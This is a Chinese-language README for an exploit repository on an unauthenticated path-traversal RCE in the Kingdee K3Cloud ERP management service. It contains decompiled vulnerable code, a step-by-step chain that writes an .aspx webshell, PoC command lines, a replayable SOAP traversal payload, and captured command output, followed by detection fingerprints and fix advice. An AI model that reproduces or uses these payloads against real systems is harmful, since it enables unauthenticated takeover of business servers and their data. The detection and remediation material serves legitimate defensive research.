# Kingdee K3Cloud — K3CloudManager WCF DeployService Unauthenticated RCE

> **金蝶云星空 K3Cloud `K3CloudManager` 服务 WCF 部署端点未授权任意文件写 → 远程代码执行**
>
> - 实测版本：K3Cloud **9.0.553.10**（产品线 "9.1"），默认安装即存在利用面
> - 漏洞类型：**CWE-22 路径穿越** + **CWE-306 缺失认证**（独立于已知的 `SubmitTask` 反序列化漏洞，与其补丁无关）
> - 认证要求：**无需任何凭据**
> - 入口：`http://<host>:8098/App/mservice`（独立端口，**不经过 IIS 站点管线，金蝶 WAF 全部规则对其无效**）；`net.tcp://<host>:8088/App/mservice` 托管同一契约、同样无认证
> - **前置条件：目标 8098 入站放行**。默认 Windows 防火墙拦截四个端口——不放行时仅本机回环可利用（本机 RCE 原语）；放行后即为**远程未认证 RCE**（分布式部署/管理网场景必然放行；2026-12-17 跨主机实测打通，见「一、漏洞概述」网络可达性对照表）
> - 写入身份：**LocalSystem**
> - 归属证明：该服务为金蝶安装程序默认安装的原厂组件，证据链见 **[evidence/README.md](evidence/README.md)**（安装器日志、服务注册表、PE 签名、官方客户端白名单等 8 项，附核验命令）

---

## 一、漏洞概述

K3Cloud 安装会部署一个名为 `K3CloudManager` 的 Windows 服务（`Kingdee.BOS.Management.ManagementService.exe`，以 `LocalSystem` 运行）。该服务通过 WCF 对外托管部署接口 `IWebServerDeployer`——共 **134 个操作**——绑定配置为：

```csharp
BasicHttpBinding { Security.Mode = BasicHttpSecurityMode.None }   // 无传输安全、无消息安全、无认证
```

配置文件写的是 `localhost`，服务实际监听在对外网卡接口上（跨主机实测证明监听不限于回环：防火墙放行 8098 前从第二台主机连接超时、放行后立即可达；`netstat` Local Address 未留档，是否 `0.0.0.0` 全网卡未确认）。**默认 Windows 防火墙拦截四个端口入站**——此时外部主机不可达；8098 放行后即为未认证远程可达，任何人可获取 `?wsdl` 并调用全部操作。

**暴露端口（实测全部由 `K3CloudManager` 服务监听，均无认证）**：

| 端口 | 协议 | 托管契约 |
|---|---|---|
| 8098 | http | `IWebServerDeployer`（134 操作）— 本仓库利用入口 |
| **8088** | **net.tcp** | **同一契约 `IWebServerDeployer`，同样 `Security.Mode=None`** |
| 8097 | http | `IHostProxy`（`RestartHostProxy`） |
| 8087 | net.tcp | `IHostProxy` |

`net.tcp` 端点为二进制协议；WAF/IIS 层对这四个端口均无覆盖。

**网络可达性（前置条件，跨主机实测 2026-12-17：攻击机 172.20.10.2 → 目标 172.20.10.6）**：

| 防火墙状态 | 8098/8097/8087/8088 | 对照（80/443/3389） |
|---|---|---|
| 放行前（默认） | 全部 connect 超时（filtered） | open |
| 仅放行 8098 后 | 8098 立即可达：WSDL 200 / 64380B、匿名 `GetAPIVersion()=6`；8097/8087/8088 仍超时 | open |

判定：

- 服务监听**不限于回环**（拦截发生在防火墙而非绑定：唯一变量是放行规则）。
- **默认安装（未放行）→ 本机未认证 RCE 原语**；回环流量不过防火墙，本机利用不受影响。
- **8098 放行 → 远程未认证 RCE**：实测全链打通（写入 `WebSite\RptTimingFilePath\k3be8904d1.aspx`，`whoami & hostname` 回显 `nt authority\network service` / `bangwan`）。分布式部署（管理中心与业务服务器分离）场景这些端口必须对管理网开放，属必然放行。

其中文件上传接口由两步组成：

```csharp
// Step 1: 任意字节落盘, 返回 GUID
public string BeginPostStream(Stream stream) {
    string text = Path.Combine(PostStreamPath, Guid.NewGuid().ToString());
    using (FileStream fs = new FileStream(text, FileMode.OpenOrCreate, FileAccess.Write)) {
        byte[] buf = new byte[1048576];
        for (int n = stream.Read(buf, 0, buf.Length); n > 0; n = stream.Read(buf, 0, buf.Length))
            fs.Write(buf, 0, n);                      // 无类型/扩展名/内容校验
    }
    return Path.GetFileName(text);
}

// Step 2: 把上传文件移动到 newName 指定的位置 —— 根因所在
public string EndPostStream(string orgFileName, string newName) {
    string src = Path.Combine(PostStreamPath, orgFileName);
    string text = Path.Combine(InstallLogPath, "ManagementService");
    text = Path.Combine(text, "KDExtPkg");
    text = Path.Combine(text, newName);              // ★ newName 来自请求体, 无任何路径校验
    if (File.Exists(text)) File.Delete(text);        // ★ 可覆盖任意已存在文件
    File.Move(src, text);                            // ★ 任意位置写入任意内容 (SYSTEM 身份)
    return text;
}
```

`newName` 直接拼接进 `Path.Combine`，没有 `..` 检查、没有 `GetFullPath` 规范化、没有根目录白名单。攻击者由此可以 **SYSTEM 权限向服务器任意路径写入任意内容**。

---

## 二、利用链

> 前置：目标 8098 入站放行（默认 Windows 防火墙拦截时仅本机回环可利用，见「一、漏洞概述」网络可达性对照表）。

```
攻击者 ──SOAP──▶ http://<host>:8098/App/mservice                (无认证)
                    │
                    ├─ ① BeginPostStream(stream = base64(webshell))
                    │       → 任意字节落到 Temp\ManagementService\PostStream\{GUID}
                    │
                    └─ ② EndPostStream(orgFileName = GUID,
                    │                    newName    = ..\..\..\WebSite\RptTimingFilePath\x.aspx)
                            Path.Combine(KDExtPkg, newName) 穿越 → SYSTEM 身份写入站点目录
攻击者 ──GET───▶ http://<host>/k3cloud/RptTimingFilePath/x.aspx   (Cmd: whoami)
                    │
                    └─ ③ IIS 编译执行 .aspx → Process.Start → 命令输出回显
```

**相对路径计算**：写入基准目录为 `{InstallRoot}\K3Cloud\Temp\ManagementService\KDExtPkg\`，到站点根 `{InstallRoot}\K3Cloud\WebSite\` 需回退三层 `..\..\..\`。`newName` 传入绝对路径（`C:\...`）同样生效——`Path.Combine` 遇 rooted path 时直接丢弃基准。

**执行目录选择**：金蝶在 `Web.config` 中仅对 `TempfilePath`、`TemplateFiles`、`FileUpLoadServices/FileUpLoadsTempfilePath` 设置了 `handlers accessPolicy="Read"`（禁脚本），`UploadFiles` 被专用 handler 接管（返回 404）。站点根下其余数十个目录（如 `RptTimingFilePath`）无任何限制，写入的 `.aspx` 即被 IIS 编译执行。

---

## 三、复现

### PoC

```bash
python poc_k3cloud_wcf_rce.py -u <target_uri> [-c <命令>] [-w <站点URI>]

python poc_k3cloud_wcf_rce.py -u http://10.0.0.5:8098/App/mservice
python poc_k3cloud_wcf_rce.py -u http://10.0.0.5:8098 -c "whoami & ipconfig | findstr IPv4"
python poc_k3cloud_wcf_rce.py -u http://10.0.0.5:8098 -c "type C:\Windows\win.ini"
python poc_k3cloud_wcf_rce.py -u http://10.0.0.5/k3cloud
```

实测输出：

```
[*] 目标: WCF=http://127.0.0.1:8098/App/mservice  WEB=http://127.0.0.1:80/k3cloud/
[*] WCF 端点未认证可达 (GetAPIVersion=6)
[*] 穿越写入成功: C:\Program Files (x86)\Kingdee\K3Cloud\Temp\ManagementService\KDExtPkg\..\..\..\WebSite\RptTimingFilePath\k39e86fe93.aspx
[+] RCE 成功 | webshell: http://127.0.0.1:80/k3cloud/RptTimingFilePath/k39e86fe93.aspx
[+] 命令输出:
nt authority\network service
<hostname>
```

跨主机实测输出（2026-12-17，攻击机 172.20.10.2 → 目标 172.20.10.6，目标防火墙放行 8098 后）：

```
$ python poc_k3cloud_wcf_rce.py -u http://172.20.10.6:8098/App/mservice -c "whoami & hostname"
[*] 目标: WCF=http://172.20.10.6:8098/App/mservice  WEB=http://172.20.10.6/k3cloud/  命令='whoami & hostname'
[*] WCF 端点未认证可达 (GetAPIVersion=6)
[*] 穿越写入成功: C:\Program Files (x86)\Kingdee\K3Cloud\Temp\ManagementService\KDExtPkg\..\..\..\WebSite\RptTimingFilePath\k3be8904d1.aspx
[+] RCE 成功 | webshell: http://172.20.10.6/k3cloud/RptTimingFilePath/k3be8904d1.aspx
[+] 命令输出:
nt authority\network service
bangwan
```

### 原始数据包（三步，可直接重放）

**Step 1** — `packets/wcf_1_beginpoststream.txt`（上传，body 为 base64 包装的 webshell）
**Step 2** — `packets/wcf_2_endpoststream.txt`（穿越写入；把 `REPLACE_WITH_GUID_FROM_STEP1` 换成 Step 1 响应中的 `<BeginPostStreamResult>`）
**Step 3** — `packets/wcf_3_trigger.txt`（触发执行；改 `Cmd` 头换命令）

Step 2 的关键请求体：

```xml
<s:Envelope xmlns:s="http://schemas.xmlsoap.org/soap/envelope/"><s:Body>
  <EndPostStream xmlns="http://tempuri.org/">
    <orgFileName>474a71c7-e875-48be-bef2-f8ee469f2121</orgFileName>
    <newName>..\..\..\WebSite\RptTimingFilePath\x.aspx</newName>
  </EndPostStream>
</s:Body></s:Envelope>
```

服务端日志（`Services\ManagementService\Log\<date>\Cloud.log`）无异常地记录了整个过程：

```
INFO - Begin Upload file:...\PostStream\6996a572-...
INFO - Finish post file:...\PostStream\6996a572-...
INFO - End upload file 6996a572-...=>..\..\..\WebSite\RptTimingFilePath\k32b1d6079.aspx
```

落盘文件属主为 `BUILTIN\Administrators`（SYSTEM 写入）。

---

## 四、构造细节（实测踩坑）

| # | 细节 | 原因 |
|---|---|---|
| 1 | SOAPAction 必须是 `http://tempuri.org/IWebServerDeployer/<Method>`（带接口名） | 缺接口名返回 `ActionNotSupported` |
| 2 | `BeginPostStream` 的流内容以 **base64 放在 SOAP 信封 `<stream>` 元素内** | 端点要求 `Content-Type: text/xml`，裸 `application/octet-stream` 返回 415 |
| 3 | 相对穿越**三层** `..\..\..\` | `KDExtPkg → ManagementService → Temp → K3Cloud`；两层落到 `Temp\` 导致 `DirectoryNotFoundException` |
| 4 | 执行目录选 `RptTimingFilePath` 等未加固目录 | `TempfilePath`/`TemplateFiles` 被设 `accessPolicy="Read"`；`UploadFiles` 被 handler 接管返回 404.0 |
| 5 | 写入文件属主为 `Administrators`/`SYSTEM` | 服务以 LocalSystem 运行；低权限账户无法删除测试残留 |


## 五、检测与修复

**检测指纹**

- 到 `:8098/App/mservice` / `:8097/App/hostproxy` 的任何非管理中心来源连接，以及 `:8088` / `:8087`（net.tcp）上的外部连接
- `GetWebSites` 调用（返回全量 IIS 配置）或 `CreateVirtualDirectory` 调用（任意目录挂载）
- SOAPAction 含 `IWebServerDeployer/BeginPostStream` 或 `/EndPostStream`
- `EndPostStream` 请求体 `<newName>` 含 `..` 或 `:\`
- `Services\ManagementService\Log\*\Cloud.log` 中出现 `End upload file ...=>..\`
- `WebSite\` 下出现属主为 `Administrators`/`SYSTEM` 的非预期 `.aspx`

**修复建议**

1. WCF 绑定加认证（`Security.Mode` → `TransportWithMessageCredential` 或自定义验证器）；`ClientIdentity` 配置项已存在，应在消息层强制校验
2. 端点绑定收敛到 `127.0.0.1`（配置虽写 `localhost`，实测监听在对外接口），防火墙默认拒绝 **8097/8098/8087/8088** 入站；分布式部署必须开放时仅对管理网段放行，并配合第 1 条的认证
3. `EndPostStream` 对 `newName` 做 `Path.GetFileName()` 白名单化，或 `Path.GetFullPath` 后校验落在 `KDExtPkg` 根内
4. `CreateVirtualDirectory` 的 `physicalPath` 限定在安装根目录内
5. `BeginPostStream` 校验扩展名/内容类型
6. `IWebServerDeployer` 是部署期操作，运行期生产环境不应对外可达；`IncludeExceptionDetailInFaults` 置 false

---

## 六、文件

```
k3cloud-wcf-rce/
├── README.md
├── poc_k3cloud_wcf_rce.py          # 完整利用链 (参数化目标/端口/命令, 带未认证探测与目录回退)
├── packets/
│   ├── wcf_1_beginpoststream.txt   # Step 1 原始 SOAP 请求
│   ├── wcf_2_endpoststream.txt     # Step 2 原始 SOAP 请求 (含穿越 payload)
│   └── wcf_3_trigger.txt           # Step 3 原始 GET (含 Cmd 头)
└── analysis/
    └── K3Cloud-WCF-未认证任意文件写RCE-原理分析.md   # 反编译代码逐段分析
```

关键代码位置（反编译自原厂 DLL）：

- `WCFHostFactory.CreateBasicHttpBindingHost`（Security.Mode=None）— `Kingdee.BOS.Management.ManagementService.exe`
- `WebServerDeployer.BeginPostStream` / `EndPostStream` — `Kingdee.BOS.Management.ManagementService.Core.dll`
- `IWebServerDeployer` 契约（134 操作）— `Kingdee.BOS.DeployService.Contract.dll`
- 端点配置 — `Services\ManagementService\Kingdee.BOS.Management.ManagementService.exe.Config`

---

## 七、免责声明

本仓库内容仅用于**授权安全研究与企业自有资产的漏洞验证**。使用者应遵守所在地法律法规，未经授权对他人系统进行测试属违法行为，由此产生的一切后果与作者无关。
